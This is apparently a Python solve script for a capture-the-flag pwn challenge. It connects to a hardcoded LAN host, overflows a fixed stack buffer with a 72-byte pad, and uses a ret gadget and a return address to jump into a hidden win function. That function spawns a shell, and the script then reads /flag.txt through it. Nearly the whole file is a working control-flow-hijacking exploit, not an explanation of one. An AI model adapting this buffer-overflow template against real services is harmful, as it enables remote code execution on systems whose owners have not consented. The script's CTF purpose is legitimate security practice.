#!/usr/bin/env python3
"""Exploit for CTF Da Nang 2026 - Pwn Challenge 3.

Bug chain:
1. diagnostic string is passed directly to printf, giving a format-string leak.
2. model name is read into a fixed stack buffer, giving a saved-RIP overwrite.
3. ret2win into the hidden vault function, with one ret gadget for stack alignment.

Usage:
    python3 solve.py [HOST] [PORT]

Default target is the LAN instance used during solving.
"""

import socket
import struct
import sys
import time

HOST = sys.argv[1] if len(sys.argv) > 1 else "172.31.102.101"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 10134

OFFSET = 72
RET = 0x401204
WIN = 0x4012B6


def p64(x: int) -> bytes:
    return struct.pack("<Q", x)


def recv_until(sock: socket.socket, marker: bytes, timeout: float = 2.0) -> bytes:
    sock.settimeout(timeout)
    data = b""
    while marker not in data:
        try:
            chunk = sock.recv(4096)
        except socket.timeout:
            break
        if not chunk:
            break
        data += chunk
    return data


def main() -> None:
    payload = b"A" * OFFSET + p64(RET) + p64(WIN)

    with socket.create_connection((HOST, PORT), timeout=5) as s:
        banner = recv_until(s, b"Enter diagnostic string:")
        print(banner.decode(errors="replace"), end="")

        # diagnostic can be any safe string for the final exploit.
        s.sendall(b"ok\n")
        stage = recv_until(s, b"Enter model name:")
        print(stage.decode(errors="replace"), end="")

        # Overflow model-name buffer and return into vault/win.
        s.sendall(payload + b"\n")
        time.sleep(0.3)

        # win() spawns /bin/sh. Close the write side after asking for the flag
        # so the child shell flushes output and exits cleanly.
        s.sendall(b"cat /flag.txt\n")
        s.shutdown(socket.SHUT_WR)

        s.settimeout(3)
        while True:
            try:
                data = s.recv(4096)
            except socket.timeout:
                break
            if not data:
                break
            print(data.decode(errors="replace"), end="")


if __name__ == "__main__":
    main()
